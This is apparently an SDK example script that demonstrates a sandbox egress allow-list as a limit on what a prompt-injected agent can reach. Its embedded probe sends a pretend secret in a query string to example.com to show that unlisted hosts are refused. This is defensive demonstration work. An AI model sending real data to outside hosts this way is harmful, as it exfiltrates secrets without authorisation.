"""Bound what a possibly prompt-injected agent can reach: an egress allow-list on kosa8 Cloud.

    pip install "kosa8>=0.8.0"
    export KOSA8_API_KEY=k8c_live_...
    python egress_allow_list.py

What it does:
  1. creates a sandbox (the `python` template) whose network allows only the
     `pypi` preset (pypi.org, files.pythonhosted.org)
  2. runs what a hijacked agent might run: fetch from PyPI (allowed), then try
     to send data to a host that is not on the list (refused on the host)
  3. narrows the policy while the sandbox runs to no network at all, and shows
     PyPI is now refused too
  4. deletes the sandbox (always)

The allow-list does not stop prompt injection. It limits where a hijacked
agent can connect, so data cannot be sent to hosts you did not list.
"""

import sys

import kosa8
from kosa8 import Kosa8ApiError

PROBE = r"""
import urllib.request
def probe(url):
    try:
        with urllib.request.urlopen(url, timeout=8) as r:
            return "reached (HTTP %d)" % r.status
    except Exception as e:
        return "refused (%s)" % type(e).__name__
print("pypi.org (on the list):     ", probe("https://pypi.org/simple/requests/"))
print("example.com (not on list):  ", probe("https://example.com/?leak=pretend-secret"))
"""


def main():
    cloud = kosa8.Cloud()  # reads KOSA8_API_KEY
    box = None
    try:
        box = cloud.sandboxes.create(template="python", egress={"presets": ["pypi"]}, ttl_s=600)
        print("sandbox:", box.id)
        print("enforced:", box.egress().get("enforced"))

        print("\n-- with the allow-list --")
        print(box.exec(["python3", "-c", PROBE], timeout_s=60).stdout, end="")

        print("\n-- narrowed to no network while it runs --")
        print("enforced:", box.set_egress(internet=False).get("enforced"))
        print(box.exec(["python3", "-c", PROBE], timeout_s=60).stdout, end="")
    except Kosa8ApiError as e:
        print("kosa8 refused:", e.agent_message or e, file=sys.stderr)
        if e.upgrade_url:
            print("see:", e.upgrade_url, file=sys.stderr)
        return 1
    finally:
        if box is not None:
            box.delete()
            print("\ndeleted sandbox", box.id)
    return 0


if __name__ == "__main__":
    sys.exit(main())
